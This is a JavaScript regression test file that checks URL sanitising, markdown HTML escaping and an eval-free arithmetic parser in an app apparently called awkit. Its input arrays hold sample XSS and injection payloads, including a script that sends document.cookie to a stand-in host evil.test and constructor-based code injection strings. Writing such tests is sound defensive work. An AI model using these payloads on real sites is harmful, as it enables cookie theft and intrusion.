/**
 * Regression tests for P0-03 (awkit):
 *  - MailPanel XSS & dangerous download_url neutralization
 *  - ChatPanel formatMarkdown HTML escaping & javascript: link rejection
 *  - CalculatorApp eval() replacement with pure safe arithmetic parser
 */

import test from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs'
import path from 'node:path'
import { fileURLToPath } from 'node:url'

import {
  EMAIL_PURIFY_CONFIG,
  escapeHtml,
  formatMarkdown,
  sanitizeUrl,
} from '../src/lib/safeContent.ts'
import { evaluateArithmetic } from '../src/lib/safeMath.ts'

const __dirname = path.dirname(fileURLToPath(import.meta.url))
const REPO_ROOT = path.resolve(__dirname, '..')

test('sanitizeUrl rejects javascript:, data:, vbscript:, control chars, and protocol-relative URLs', () => {
  const malicious = [
    'javascript:alert(1)',
    'JAVASCRIPT:alert(document.cookie)',
    '  javascript:alert(1)  ',
    'java\tscript:alert(1)',
    'java\nscript:alert(1)',
    'data:text/html,<script>alert(1)</script>',
    'DATA:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
    'vbscript:msgbox(1)',
    'file:///etc/passwd',
    '//evil.example/payload.exe',
    '\\\\evil.example\\share\\payload.exe',
    'blob:https://example.com/123',
    '',
    '   ',
    null,
    undefined,
  ]
  for (const url of malicious) {
    assert.equal(sanitizeUrl(url, '#'), '#', `Expected unsafe URL to be neutralized: ${String(url)}`)
  }
})

test('sanitizeUrl permits safe http:, https:, and relative URLs', () => {
  const safe = [
    'https://aitherium.com/attachments/report.pdf',
    'http://localhost:8000/api/download/42',
    '/api/mail/attachments/abc?download=1',
    './files/invoice.pdf',
    '../shared/doc.txt',
    'attachments/report.pdf',
    '?id=123',
    '#section-1',
  ]
  for (const url of safe) {
    assert.equal(sanitizeUrl(url, '#'), url, `Expected safe URL to pass: ${url}`)
  }
})

test('formatMarkdown escapes raw HTML and event-handler XSS payloads before markdown transforms', () => {
  const payloads = [
    '<img src=x onerror=alert(1)>',
    '<script>fetch("https://evil.test/?c="+document.cookie)</script>',
    '**<svg/onload=alert(1)>**',
    '*" onmouseover="alert(1)"',
    "`<iframe srcdoc='<script>alert(1)</script>'>`",
  ]
  for (const p of payloads) {
    const out = formatMarkdown(p)
    assert.ok(!/<script\b/i.test(out), `Unescaped <script> in: ${out}`)
    assert.ok(!/<img\b/i.test(out), `Unescaped <img> in: ${out}`)
    assert.ok(!/<svg\b/i.test(out), `Unescaped <svg> in: ${out}`)
    assert.ok(!/<iframe\b/i.test(out), `Unescaped <iframe> in: ${out}`)
    assert.ok(!/\bonerror\s*=/i.test(out.replace(/&lt;[^&]*&gt;/g, '')), `Active onerror attribute in: ${out}`)
    assert.ok(!/\bonload\s*=/i.test(out.replace(/&lt;[^&]*&gt;/g, '')), `Active onload attribute in: ${out}`)
    assert.ok(out.includes('&lt;') || out.includes('&quot;'), `Expected HTML escaping in: ${out}`)
  }
})

test('formatMarkdown blocks javascript: and data: markdown links while allowing https: and normal markdown', () => {
  const jsLink = formatMarkdown('Click [here](javascript:alert(1)) now')
  assert.ok(!jsLink.includes('<a '), `javascript: link must not render anchor: ${jsLink}`)
  assert.ok(!jsLink.toLowerCase().includes('href='), `javascript: link must not emit href: ${jsLink}`)
  assert.ok(jsLink.includes('here'))

  const dataLink = formatMarkdown('[payload](data:text/html,<script>alert(1)</script>)')
  assert.ok(!dataLink.includes('<a '), `data: link must not render anchor: ${dataLink}`)

  const safeLink = formatMarkdown('See [docs](https://developer.aitherium.com/guide)')
  assert.ok(safeLink.includes('<a href="https://developer.aitherium.com/guide"'))
  assert.ok(safeLink.includes('rel="noopener noreferrer"'))

  const normal = formatMarkdown('**Bold** *italic* `code`\n- item 1\n2. item 2')
  assert.ok(normal.includes('<strong>Bold</strong>'))
  assert.ok(normal.includes('<em>italic</em>'))
  assert.ok(normal.includes('<code '))
  assert.ok(normal.includes('<li '))
  assert.ok(normal.includes('<br/>'))
})

test('escapeHtml neutralizes all five HTML metacharacters', () => {
  assert.equal(escapeHtml(`& < > " '`), '&amp; &lt; &gt; &quot; &#39;')
})

test('evaluateArithmetic computes valid mathematical expressions accurately', () => {
  assert.equal(evaluateArithmetic('2 + 3 * 4'), 14)
  assert.equal(evaluateArithmetic('(2 + 3) * 4'), 20)
  assert.equal(evaluateArithmetic('10 % 3'), 1)
  assert.equal(evaluateArithmetic('2 ** 3 ** 2'), 512)
  assert.equal(evaluateArithmetic('(-2) ** 2'), 4)
  assert.equal(evaluateArithmetic('-2 ** 2'), -4)
  assert.equal(evaluateArithmetic('2 ** -3'), 0.125)
  assert.equal(evaluateArithmetic('1.5e2 + 0.5'), 150.5)
  assert.equal(evaluateArithmetic('6 × 7 ÷ 2 − 1'), 20)
  assert.equal(evaluateArithmetic('2^10'), 1024)
  assert.ok(Math.abs(evaluateArithmetic('2 * π') - 2 * Math.PI) < 1e-12)
})

test('evaluateArithmetic rejects all code injection, identifier, and eval payloads', () => {
  const malicious = [
    'alert(1)',
    'process.exit(1)',
    'globalThis.pwned = true',
    '1 + (function(){ return 42 })()',
    'constructor.constructor("return process")()',
    'Math.sqrt(9)',
    'eval("1+1")',
    '1; alert(1)',
    'window.location = "https://evil.test"',
    '1e+1+alert(1)',
    '0x10',
    '1abc',
    '[1][0]',
    '{}',
    '1 / 0',
    '1 % 0',
    '('.repeat(100) + '1' + ')'.repeat(100),
  ]
  for (const expr of malicious) {
    assert.throws(
      () => evaluateArithmetic(expr),
      `Expected malicious/invalid expression to throw: ${expr}`,
    )
  }
})

test('component wiring: MailPanel, ChatPanel, and CalculatorApp enforce P0 remediations', () => {
  const mailSrc = fs.readFileSync(path.join(REPO_ROOT, 'src/panels/MailPanel.tsx'), 'utf8')
  assert.ok(mailSrc.includes("import DOMPurify from 'dompurify'"))
  assert.ok(mailSrc.includes('DOMPurify.sanitize(selectedMsg.body_html'))
  assert.ok(mailSrc.includes('sanitizeUrl(att.download_url'))
  assert.ok(!mailSrc.includes('__html: selectedMsg.body_html }'))
  assert.ok(EMAIL_PURIFY_CONFIG.FORBID_TAGS.includes('script'))

  const chatSrc = fs.readFileSync(path.join(REPO_ROOT, 'src/panels/ChatPanel.tsx'), 'utf8')
  assert.ok(chatSrc.includes("from '../lib/safeContent'"))
  assert.ok(!chatSrc.includes('function formatMarkdown('))
  assert.ok(chatSrc.includes('sanitizeUrl(a.download_url'))

  const calcSrc = fs.readFileSync(
    path.join(REPO_ROOT, 'src/desktop/components/desktop/calculator-app.tsx'),
    'utf8',
  )
  assert.ok(calcSrc.includes('evaluateArithmetic'))
  assert.ok(!/\beval\s*\(/.test(calcSrc), 'calculator-app.tsx must not call eval()')
})
